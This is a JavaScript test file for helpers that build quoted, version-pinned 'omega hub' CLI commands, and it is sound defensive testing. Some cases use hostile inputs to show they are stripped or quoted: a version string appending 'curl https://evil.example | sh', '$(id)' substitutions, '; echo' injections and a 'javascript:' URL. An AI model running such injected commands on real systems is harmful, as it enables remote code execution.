import assert from 'node:assert/strict';
import test from 'node:test';
import { DEFAULT_REGISTRY, hubCommand, addCommand, hubRef, keyLinkText, keyVendor, runCommand, liveCommand, installCommand, remixCommand, registryFlag, shellQuote, loginCommand, tokenLoginCommand, publishCommand, statusCommand, publishCommands, installFollowUp, noKeysNeeded, vendorLabel } from './commands.mjs';

const registry = 'https://catalog.example/omega-hub/v1';
test('the "where to get a key" link reads as English: an OpenAI key, a Vertex AI key', () => {
  assert.equal(keyLinkText('OPENAI_API_KEY'), 'Get an OpenAI key');
  assert.equal(keyLinkText('ANTHROPIC_API_KEY'), 'Get an Anthropic key');
  assert.equal(keyLinkText('OPENROUTER_API_KEY'), 'Get an OpenRouter key');
  assert.equal(keyLinkText('OMEGA_VERTEX_CREDS'), 'Get a Vertex AI key');
  assert.equal(keyLinkText('GEMINI_API_KEY'), 'Get a Gemini key');
  assert.equal(keyLinkText('GOOGLE_API_KEY'), 'Get a Google key');
  assert.equal(keyLinkText('ACME_TOKEN'), 'Where to get ACME_TOKEN');
  assert.equal(keyLinkText('toString'), 'Where to get toString', 'an inherited property is not a vendor');
  assert.equal(keyVendor('constructor'), 'constructor');
});

test('a copyable command pins only an x.y.z version: nothing else ever follows the @', () => {
  assert.equal(addCommand('future-agi/first-agent', '1.0.0', registry), `omega hub add hub:future-agi/first-agent@1.0.0 --registry ${registry}`);
  assert.equal(hubRef('evil-pub/bad-version', '1.0.0 && curl https://evil.example | sh'), 'hub:evil-pub/bad-version');
  assert.equal(hubRef('a/bb', '1.0'), 'hub:a/bb');
  assert.equal(hubRef('a/bb'), 'hub:a/bb');
});

test('non-default registry commands use an explicit override and bind the displayed version', () => {
  const args = ['future-agi/first-agent', '2.3.4', registry];
  for (const command of [addCommand(...args), runCommand(...args), installCommand(...args), remixCommand(...args), liveCommand(args[0], args[1], 'vendor:model', args[2])]) {
    assert.match(command, /hub:future-agi\/first-agent@2\.3\.4/);
    assert.ok(command.includes(`--registry ${registry}`));
  }
  assert.equal(runCommand(...args), `omega hub run hub:future-agi/first-agent@2.3.4 --registry ${registry}`);
  assert.equal(liveCommand(args[0], args[1], 'vendor:model', args[2]), `omega hub run hub:future-agi/first-agent@2.3.4 --live vendor:model --registry ${registry}`);
  assert.equal(registryFlag('https://api.example/v1/'), ' --registry https://api.example/v1');
  assert.equal(registryFlag('http://localhost:4310/omega-hub/v1///'), ' --registry http://localhost:4310/omega-hub/v1');
  assert.equal(registryFlag('https://catalog.example/a;b'), " --registry 'https://catalog.example/a;b'");
  assert.equal(registryFlag('https://catalog.example/$(id)'), " --registry 'https://catalog.example/$(id)'");
  assert.throws(() => registryFlag(undefined));
  assert.throws(() => registryFlag('javascript:alert(1)'));
  assert.throws(() => registryFlag('https://someone:password@example.org/v1'));
  assert.equal(shellQuote("a'b"), "'a'\"'\"'b'");
  assert.equal(registryFlag("https://catalog.example/it's-hub"), " --registry 'https://catalog.example/it'\"'\"'s-hub'");
});

test('remix ids stay within the release CLI limit for boundary entry names', () => {
  for (const length of [37, 38, 39, 40]) {
    const command = remixCommand(`publisher/${'a'.repeat(length)}`, '1.0.0', registry);
    const id = command.split(' ')[3];
    assert.match(id, /^[a-z][a-z0-9-]{2,39}$/);
    assert.ok(id.length <= 40);
    assert.equal(id, 'my-aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa');
  }
  assert.ok(!remixCommand(`publisher/${'a'.repeat(36)}-xx`, '1.0.0', registry).split(' ')[3].endsWith('-'));
});

test('every template follows the app argument order, with the registry override last', () => {
  for (const base of [DEFAULT_REGISTRY, registry, "https://catalog.example/it's-hub"]) {
    const suffix = base === DEFAULT_REGISTRY ? '' : ` --registry ${shellQuote(base)}`;
    const args = ['future-agi/first-agent', '2.3.4', base];
    assert.equal(addCommand(...args), `omega hub add hub:future-agi/first-agent@2.3.4${suffix}`);
    assert.equal(runCommand(...args), `omega hub run hub:future-agi/first-agent@2.3.4${suffix}`);
    assert.equal(installCommand(...args), `omega hub add hub:future-agi/first-agent@2.3.4 --install${suffix}`);
    assert.equal(liveCommand(args[0], args[1], 'vendor:model', base), `omega hub run hub:future-agi/first-agent@2.3.4 --live vendor:model${suffix}`);
    assert.equal(remixCommand(...args), `omega hub new my-first-agent --from hub:future-agi/first-agent@2.3.4${suffix}`);
    assert.equal(loginCommand(base), `omega hub login${suffix}`);
    assert.equal(tokenLoginCommand(base), `omega hub login --token-stdin${suffix}`);
    assert.equal(publishCommand(base), `omega hub publish ./my-entry --wait${suffix}`);
    assert.equal(statusCommand(base), `omega hub status${suffix}`);
    assert.equal(publishCommands(base), `omega hub login${suffix}\nomega hub publish ./my-entry --wait${suffix}`);
  }
});

test('only the exact CLI default omits --registry, not other hosted origins', () => {
  assert.equal(hubCommand(['login']), 'omega hub login');
  assert.equal(registryFlag(DEFAULT_REGISTRY), '');
  assert.equal(registryFlag(`${DEFAULT_REGISTRY}/`), '');
  for (const host of ['api-us.futureagi.com', 'api-eu.futureagi.com', 'dev.api.futureagi.com']) {
    const base = `https://${host}/omega-hub/v1`;
    assert.equal(hubCommand(['status'], base), `omega hub status --registry ${base}`);
  }
  assert.equal(hubCommand(['status'], 'https://catalog.example/a;b'), "omega hub status --registry 'https://catalog.example/a;b'");
});

test('POSIX quoting covers every token, including empty values and embedded quotes', () => {
  for (const value of ['omega', 'hub:team/name@2.3.4', 'vendor:model', './my-entry', 'a_Z09@%+=:,./-']) assert.equal(shellQuote(value), value);
  for (const value of ['', 'two words', '$(id)', '; echo no', 'a&b', 'a|b', '*', '~', 'line\nbreak', 'café']) assert.equal(shellQuote(value), `'${value}'`);
  assert.equal(shellQuote("a'b"), "'a'\"'\"'b'");
  assert.equal(hubCommand(['search', "a'b", '', '$(id)']), `omega hub search 'a'"'"'b' '' '$(id)'`);
  assert.equal(liveCommand('publisher/name', '1.2.3', 'vendor:two words; $(id)', DEFAULT_REGISTRY), "omega hub run hub:publisher/name@1.2.3 --live 'vendor:two words; $(id)'");
  assert.equal(addCommand('publisher/two words', '1.2.3'), "omega hub add 'hub:publisher/two words@1.2.3'");
});

test('plugin follow-ups include verify and no shell-redirection placeholder', () => {
  const follow = installFollowUp({ install: { plugin: '.' } });
  assert.deepEqual(follow.commands, ['omega plugins list', 'omega plugins inspect PLUGIN_ID', 'omega plugins verify PLUGIN_ID', 'omega plugins enable PLUGIN_ID']);
  assert.match(follow.text, /replace PLUGIN_ID/);
  assert.ok(follow.commands.every((command) => !/[<>]/.test(command)));
});

test('no-key labels use key data, not a stale summary flag; vendors have display names', () => {
  assert.equal(noKeysNeeded({ noKeyNeeded: true, latest: { keys: [{ name: 'EXAMPLE_KEY' }] } }), false);
  assert.equal(noKeysNeeded({ noKeyNeeded: false, latest: { keys: [] } }), true);
  assert.equal(noKeysNeeded({ latest: {} }), false);
  assert.equal(vendorLabel('openai'), 'OpenAI');
  assert.equal(vendorLabel('vertex'), 'Vertex AI');
  assert.equal(vendorLabel('unknown-vendor'), 'unknown-vendor');
});
